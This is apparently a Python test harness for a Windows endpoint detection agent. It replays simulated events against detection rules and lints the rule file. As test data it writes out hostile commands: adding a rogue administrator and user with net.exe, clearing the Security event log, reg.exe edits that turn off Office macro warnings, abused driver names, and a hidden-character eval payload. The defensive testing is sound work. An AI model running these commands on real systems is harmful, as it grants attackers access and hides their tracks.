     {"office_security_by_script"}),
    ("office security: outlook attachment types by wscript, kernel form",
     reg(SYS + r"\wscript.exe", r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Outlook\Security", "Level1Remove"),
     {"office_security_by_script"}),
    ("office security: macros allowed by reg.exe, sysmon form",
     reg(SYS + r"\reg.exe", r"HKU\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security\VBAWarnings", "DWORD (0x00000001)"),
     {"office_security_by_script_sysmon"}),
    ("office security: protected view off, sysmon form",
     reg(PS, r"HKU\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Excel\Security\ProtectedView\DisableAttachmentsInPV", "DWORD (0x00000001)"),
     {"office_security_by_script_sysmon"}),
    ("office security: changed in Word's own Trust Center",
     reg(OFFICE + r"\WINWORD.EXE", r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security", "VBAWarnings"), set()),
    ("office security: another value of the key",
     reg(SYS + r"\reg.exe", r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security", "UFIControls"), set()),
    ("office security: a document trusted (word itself)",
     reg(OFFICE + r"\WINWORD.EXE",
         r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security\Trusted Documents\TrustRecords",
         r"%USERPROFILE%/Downloads/a.docm"), set()),
    ("office security: some other program's Security key",
     reg(SYS + r"\reg.exe", r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Vendor\Word\Security", "VBAWarnings"), set()),
    ("office trusted location: added by a program, kernel form",
     reg(r"C:\Users\a\AppData\Local\Temp\x.exe",
         r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Excel\Security\Trusted Locations\Location9", "Path"),
     {"office_trusted_location"}),
    ("office trusted location: its other values",
     reg(r"C:\Users\a\AppData\Local\Temp\x.exe",
         r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Excel\Security\Trusted Locations\Location9", "AllowSubFolders"),
     set()),
    ("office trusted location: added by reg.exe, sysmon form",
     reg(SYS + r"\reg.exe", r"HKU\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Word\Security\Trusted Locations\Location9\Path",
         r"C:\Users\Public\\"), {"office_trusted_location_sysmon"}),
    ("office trusted location: added in Excel's own Trust Center",
     reg(OFFICE + r"\EXCEL.EXE",
         r"\REGISTRY\USER\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Office\16.0\Excel\Security\Trusted Locations\Location3", "Path"), set()),

    # ---------------- accounts and looking around
    ("net: add admin", proc(SYS + r"\net.exe", "net localgroup administrators evil /add"), {"net_admin_add"}),
    ("net: add user", proc(SYS + r"\net1.exe", "net1 user evil P@ss /add"), {"net_user_add"}),
    ("net: list users", proc(SYS + r"\net.exe", "net user"), set()),
    ("net: list admins", proc(SYS + r"\net.exe", "net localgroup administrators"), set()),
    ("wevtutil: clear", proc(SYS + r"\wevtutil.exe", "wevtutil cl Security"), {"eventlog_clear"}),
    # characters that cannot be seen (src/hidden.c): they do not hide a word, and many of them are worth a word
    ("unseen: in the middle of a word", proc(PS, "powershell Clear-Eve\u200bnt\U000E0101Log -LogName Security"), {"eventlog_clear"}),
    ("unseen: a whole program in a command", proc(r"C:\Program Files\nodejs\node.exe", "node -e \"eval(d('" + "".join(chr(0xE0100 + b) for b in b"console.log('a harmless hidden part')") + "'))\""),
     {"invisible_code_command"}),
    ("unseen: an emoji and a flag are ordinary", proc(SYS + r"\cmd.exe", "cmd /c echo \u2714\ufe0f \U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F"), set()),
    ("wevtutil: clear, from cmd", proc(SYS + r"\cmd.exe", "cmd /c wevtutil cl Security"), {"eventlog_clear"}),
    ("PowerShell: event log cleared", proc(PS, "powershell Clear-EventLog -LogName Security"), {"eventlog_clear"}),
    ("wevtutil: query", proc(SYS + r"\wevtutil.exe", "wevtutil qe Security /c:5"), set()),
    ("whoami", proc(SYS + r"\whoami.exe", "whoami /all"), {"proc_whoami"}),
    ("nltest", proc(SYS + r"\nltest.exe", "nltest /domain_trusts"), {"recon_nltest"}),
    ("psexec service", proc(r"C:\Windows\PSEXESVC.exe", "PSEXESVC.exe"), {"psexec_service"}),
    ("exec from Public", proc(r"C:\Users\Public\a.exe", "a.exe"), {"exec_from_odd_folder"}),

    # ---------------- remote control software
    ("remote tool: AnyDesk", proc(r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe", "AnyDesk.exe --service"), {"remote_tool_started"}),

    # ---------------- network (Sysmon)
    ("network: rundll32", (3, {"Image": SYS + r"\rundll32.exe", "DestinationIp": "203.0.113.5", "DestinationPort": "443"}),
     {"net_lolbin"}),
    ("network: browser", (3, {"Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "DestinationIp": "203.0.113.5"}), set()),

    # ---------------- drivers (the three forms the kernel sensor gives a path in, and Sysmon's)
    ("driver: process-killing driver, in drivers", driver(r"\SystemRoot\System32\drivers\truesight.sys"), {"drv_known_abused"}),
    ("driver: the same, Sysmon form, upper case", driver(r"C:\Windows\System32\drivers\ZAMGUARD64.SYS"), {"drv_known_abused"}),
    ("driver: the same, dropped in a profile", driver(r"\??\C:\Users\a\AppData\Local\Temp\mhyprot2.sys"),
     {"drv_known_abused", "drv_user_path"}),
    ("driver: tuning tool's driver", driver(r"\??\C:\Program Files (x86)\MSI Afterburner\RTCore64.sys"), {"drv_dual_use"}),
    ("driver: Process Explorer", driver(r"\Device\HarddiskVolume3\Windows\System32\drivers\PROCEXP152.SYS"), {"drv_dual_use"}),
    ("driver: unknown name from Temp", driver(r"\??\C:\Windows\Temp\cpuz154\cpuz154_x64.sys"), {"drv_user_path"}),
    ("driver: unknown name from SystemRoot\\Temp", driver(r"\SystemRoot\Temp\a1b2c3.sys"), {"drv_user_path"}),
    ("driver: unknown name from Downloads", driver(r"\Device\HarddiskVolume3\Users\a\Downloads\tool\x.sys"), {"drv_user_path"}),
    ("driver: Windows' own", driver(r"\SystemRoot\System32\drivers\beep.sys"), set()),
    ("driver: from the driver store", driver(r"\SystemRoot\System32\DriverStore\FileRepository\sheepdog-sensor.inf_amd64_0123456789abcdef\sheepdog-sensor.sys"), set()),
    ("driver: Defender's, from ProgramData", driver(r"\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0A1B2C3D-0000-0000-0000-000000000000}\MpKslDrv.sys"), set()),
    ("driver: a name that only ends alike", driver(r"\SystemRoot\System32\drivers\mygdrv.sys"), set()),

    # ---------------- everyday activity that must stay quiet
    ("quiet: explorer -> notepad", proc(SYS + r"\notepad.exe", 'notepad.exe "C:\\Users\\a\\Documents\\memo.txt"'), set()),
    ("quiet: explorer -> powershell window", proc(PS, "powershell.exe"), set()),
    ("quiet: cmd runs a batch file", proc(SYS + r"\cmd.exe", 'cmd.exe /c "C:\\Program Files\\App\\update.bat"'), set()),
    ("quiet: installer from Downloads", proc(r"C:\Users\a\Downloads\ZoomInstaller.exe", "ZoomInstaller.exe"), set()),
    ("quiet: updater in Temp", proc(r"C:\Users\a\AppData\Local\Temp\is-ABC.tmp\setup.tmp", "setup.tmp /SL5"), set()),
    # ---------------- rules made from Sigma that were taken narrower (tools/sigma2sheepdog.py NARROWER):
    # what set them off on real PCs must stay quiet, what they are for must still be found
    ("sigma narrower: word opens a document kept in SharePoint (a file of a Teams chat)",
     proc(OFFICE + r"\WINWORD.EXE", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n /cid EC0D6E7D-7488-4B1A-A837-2B1165E02FEF '
          '"https://example-my.sharepoint.com/personal/a_example_org/Documents/Microsoft%20Teams/report.docx" /o "%u"',
          OFFICE + r"\protocolhandler.exe"), set()),
    ("sigma narrower: excel opens a workbook kept in OneDrive",
     proc(OFFICE + r"\EXCEL.EXE", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "https://d.docs.live.net/0123456789abcdef/Documents/budget.xlsx"'), set()),
    ("sigma narrower: word is given an address somewhere else",
     proc(OFFICE + r"\WINWORD.EXE", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" http://x.example/a.docx'),
     {"sigma_4ae3e30b-b03f-43aa-87e3-b622f4048eed"}),
    ("sigma narrower: a desktop program built on Node.js starts its shell",
     proc(SYS + r"\cmd.exe", 'C:\\WINDOWS\\System32\\cmd.exe /q /d /s /c ""C:\\WINDOWS\\System32\\chcp.com" 65001 >nul & "C:\\Program Files\\PowerShell\\7\\pwsh.exe" -NoProfile -NonInteractive -File a.ps1"',
          r"C:\Users\a\AppData\Local\AnthropicClaude\app-1.0.0\claude.exe"), set()),
    ("sigma narrower: cmd /q /c chcp as the attack tool starts it",
     proc(SYS + r"\cmd.exe", 'C:\\Windows\\system32\\cmd.exe /q /c chcp 437 & hostname 1> C:\\Users\\a\\AppData\\Local\\Temp\\x.txt 2>&1', SYS + r"\rundll32.exe"),
     {"sigma_5cddf373-ef00-4112-ad72-960ac29bac34"}),
    ("sigma narrower: a tab of the Tor Browser",
     proc(r"C:\Users\a\Desktop\Tor Browser\Browser\firefox.exe", '"C:\\Users\\a\\Desktop\\Tor Browser\\Browser\\firefox.exe" -contentproc -isForBrowser -prefsHandle 2040:38716 -prefMapHandle 2044:270122',
          r"C:\Users\a\Desktop\Tor Browser\Browser\firefox.exe"), set()),
    ("sigma narrower: the Tor Browser is started",
     proc(r"C:\Users\a\Desktop\Tor Browser\Browser\firefox.exe", '"C:\\Users\\a\\Desktop\\Tor Browser\\Browser\\firefox.exe" '),
     {"sigma_62f7c9bf-9135-49b2-8aeb-1e54a6ecc13c"}),
]


def extra_cases():
    """The cases of the rules that are kept apart (extra/cases.py), where they are there."""
    path = ROOT / "extra" / "cases.py"
    if not path.exists():
        return []
    spec = importlib.util.spec_from_file_location("extra_cases", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod.cases(proc)


CASES += extra_cases()


def lint():
    """Return (rules, problems). rules: list of dicts with id/title/level/category/ja/do."""
    problems, rules, cur, cond_vals = [], [], None, None
    own = len(rules_all.text(extra=False).splitlines())      # what comes after these lines is extra/extra.rules
    for n, raw in enumerate(rules_all.text().splitlines(), 1):
        line = raw.strip(" \t\r\n")     # what the agent trims (src/rules.c), not every kind of space
        if not line or line[0] in "#;":
            continue
        if line.startswith("[") and line.lower() != "[rule]":
            # the agent takes only [rule] as the start of a rule (src/rules.c)
            problems.append(f"line {n}: '{line}' is not [rule]")
            continue
        if line.startswith("["):
            cur = {"conds": 0, "positive": 0, "line": n, "extra": n > own}
            rules.append(cur)
            cond_vals = None
            continue
        if cur is None or "=" not in line:
            problems.append(f"line {n}: not inside a rule or no '='")
            continue
        key, val = (x.strip() for x in line.split("=", 1))
        key = key.lower()
        if key in ("match", "matchnot"):
            cur["conds"] += 1
            cur.setdefault("asks", set()).add(val.split(" ", 1)[0].lower())
            cur["positive"] += key == "match"
            cond_vals = [1]
            if " " not in val:
                problems.append(f"line {n}: match has no value")
            op = val.split(" ", 1)[0].partition("|")[2].lower()
            if op not in ("", "contains", "startswith", "endswith"):
                problems.append(f"line {n}: unknown op '{op}'")
            # (a rule made from Sigma may compare the start of a command line; never of a path)
            if op == "startswith" and (not cur.get("id", "").startswith(SIGMA) or val.split("|", 1)[0] in PATH_FIELDS):
                problems.append(f"line {n}: startswith on a path breaks on the kernel sensor's \\Device\\... form")
            cur.setdefault("vals", []).append(cond_vals)
        elif key in ("or", "and"):
            if cond_vals is None:
                problems.append(f"line {n}: '{key}' with no match above it")
            else:
                cond_vals[0] += 1
        elif key in ("title", "id", "level", "category", "ja", "do", "respond", "respond_pid_field",
                     "author", "source", "license", "private"):
            cur[key] = val
        else:
            problems.append(f"line {n}: unknown key '{key}'")
    seen = set()
    for r in rules:
        where = f"rule '{r.get('id', '?')}' (line {r['line']})"
        for k in ("id", "title", "level", "category", "ja", "do"):
            if not r.get(k):
                problems.append(f"{where}: missing {k}")
        theirs = str(r.get("id", "")).startswith(SIGMA)
        for k in ("author", "source", "license"):
            # a rule from somewhere else names its author, where it is from and its licence; ours has none
            if theirs and not r.get(k):
                problems.append(f"{where}: missing {k}")
            if not theirs and r.get(k):
                problems.append(f"{where}: {k} on a rule that is not from Sigma")
        if theirs and r.get("respond"):
            problems.append(f"{where}: a rule made from Sigma must not end a program")
        if "private" in r and r["private"].lower() != "yes":
            problems.append(f"{where}: private is 'yes' or not there")
        if r.get("respond") not in (None, "kill", "block"):
            problems.append(f"{where}: respond is 'kill' or 'block'")
        if r.get("category") == "ps_script" and r.get("respond") == "kill":
            problems.append(f"{where}: a rule about a script must not end a program: any program can claim to have run one")
        if r.get("respond") == "block" and (r.get("category") != "ps_script" or r.get("asks") != {"scriptblocktext|contains"}):
            problems.append(f"{where}: 'block' is for a ps_script rule that asks for nothing but ScriptBlockText")
        if r.get("private") and r.get("respond"):
            problems.append(f"{where}: a private rule must not end a program (that would be seen at the PC)")
        if rules_all.EXTRA.exists() and bool(r.get("private")) != bool(r.get("extra")):
            problems.append(f"{where}: a private rule belongs in extra/extra.rules, and only those do")
        for k, size in (("id", 64), ("title", 256), ("ja", 256), ("author", 192)):
            if len(str(r.get(k, "")).encode("utf-8")) >= size:
                problems.append(f"{where}: {k} is too long for the agent ({size - 1} bytes)")
        if r.get("level") not in LEVELS:
            problems.append(f"{where}: level must be one of {sorted(LEVELS)}")
        if r.get("id") in seen:
            problems.append(f"{where}: duplicate id")
        seen.add(r.get("id"))
        if r["conds"] > MAX_CONDS:
            problems.append(f"{where}: {r['conds']} conditions (max {MAX_CONDS})")
        if not r["positive"]:
            problems.append(f"{where}: needs at least one 'match'")
        for v in r.get("vals", []):
            if v[0] > MAX_VALS:
                problems.append(f"{where}: a condition has {v[0]} values (max {MAX_VALS})")
    if len(rules) > MAX_RULES:
        problems.append(f"{len(rules)} rules (max {MAX_RULES})")
    return rules, problems


def event_xml(case_id, event_id, fields):
    data = "".join(f"<Data Name='{escape(k)}'>{escape(v)}</Data>" for k, v in fields.items())
    return ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
            "<Provider Name='Microsoft-Windows-Sysmon'/>"
            f"<EventID>{event_id}</EventID><TimeCreated SystemTime='2026-01-01T00:00:00.000Z'/>"
            "<Computer>RULETEST</Computer></System><EventData>"
            f"<Data Name='CaseId'>{case_id}</Data>{data}</EventData></Event>\n")


def events_text():
    return "".join(event_xml(f"c{i:03d}", ev[0], ev[1]) for i, (_, ev, _) in enumerate(CASES))


def main():
    """No argument: everything here. On a PC where the agent is not to be run (sheepdog itself is
    installed), in two halves: --emit <events.xml> writes the events and stops; the agent replays
    them elsewhere (scripts\\vm-rules-test.ps1 does it in the test VM); --check <alerts.jsonl>
    <stderr.txt> compares what it raised."""
    if len(sys.argv) == 3 and sys.argv[1] == "--emit":
        pathlib.Path(sys.argv[2]).write_text(events_text(), encoding="utf-8")
        print(f"{len(CASES)} events written to {sys.argv[2]}")
        return 0
    elsewhere = None
    if len(sys.argv) == 4 and sys.argv[1] == "--check":
        elsewhere = (pathlib.Path(sys.argv[2]), pathlib.Path(sys.argv[3]))
    elif len(sys.argv) > 1:
        print(__doc__)
        return 2
    rules, problems = lint()
    rules_file = rules_all.write()
    ids = {r.get("id") for r in rules}
    for name, _, expect in CASES:
        for rid in expect - ids:
            problems.append(f"case '{name}' expects unknown rule '{rid}'")
    covered = set().union(*(e for _, _, e in CASES))
    # raised by the agent itself, not by an event that can be replayed (src/netdev.c, src/credwatch.c, src/progseen.c, src/hidden.c, src/scripts.c, src/manyfiles.c;
    # tests/agent/netdev_test.c, tests/agent/credwatch_test.c, tests/agent/progseen_test.c, tests/agent/hidden_test.c, tests/agent/scripts_test.c, tests/agent/manyfiles_test.c)
    covered |= {r.get("id") for r in rules if r.get("category") in ("network_device", "credential_read", "program_seen", "hidden_text", "ps_script", "mass_file_change")}
    for rid in sorted(ids - covered):
        # the rules made from Sigma are set off one by one in tests/agent/rules_test.c instead
        if not str(rid).startswith(SIGMA):
            problems.append(f"rule '{rid}' has no case that fires it")
    if not elsewhere and not EXE.exists():
        print(f"build first: {EXE} not found")
        return 2

    with tempfile.TemporaryDirectory() as tmp:
        tmp = pathlib.Path(tmp)
        xml, out = tmp / "events.xml", tmp / "alerts.jsonl"
        if elsewhere:
            out = elsewhere[0]
            stderr = elsewhere[1].read_text(encoding="utf-8", errors="replace")
        else:
            xml.write_text(events_text(), encoding="utf-8")
            stderr = subprocess.run([str(EXE), "test", str(xml), "--rules", str(rules_file), "--out", str(out), "--offline"],
                                    capture_output=True, text=True, encoding="utf-8", errors="replace").stderr
        for line in stderr.splitlines():
            if "rules:" in line:
                problems.append("agent: " + line.split("] ", 1)[-1])
        loaded = re.search(r"loaded (\d+) rules", stderr)
        if not loaded or int(loaded.group(1)) != len(rules):
            problems.append(f"agent loaded {loaded.group(1) if loaded else '?'} rules, the file has {len(rules)}")
        fired = {}
        if out.exists():
            for line in out.read_text(encoding="utf-8").splitlines():
                a = json.loads(line)
                fired.setdefault(a["fields"]["CaseId"], set()).add(a["rule_id"])

    bad, also = 0, []
    for i, (name, _, expect) in enumerate(CASES):
        got = fired.get(f"c{i:03d}", set())
        # Our own rules: exactly the ones named. The rules made from Sigma may join in on something
        # that is an attack; on everyday activity (nothing expected) they must stay quiet as well.
        theirs = {x for x in got if x.startswith(SIGMA)}
        want_theirs = {x for x in expect if x.startswith(SIGMA)}
        if got - theirs != expect - want_theirs or want_theirs - theirs or (not expect and theirs):
            bad += 1
            print(f"  FAIL {name}: expected {sorted(expect) or 'nothing'}, got {sorted(got) or 'nothing'}")
        elif theirs:
            also.append((name, len(theirs)))
    if also:
        print(f"  ({len(also)} cases also set off rules made from Sigma, {sum(n for _, n in also)} in all)")
    for p in problems:
        print(f"  PROBLEM {p}")
    quiet = sum(1 for _, _, e in CASES if not e)
    print(f"{len(rules)} rules, {len(CASES)} cases ({quiet} must stay quiet): "
          f"{len(CASES) - bad} ok, {bad} failed, {len(problems)} problem(s)")
    return 1 if bad or problems else 0


if __name__ == "__main__":
    sys.exit(main())
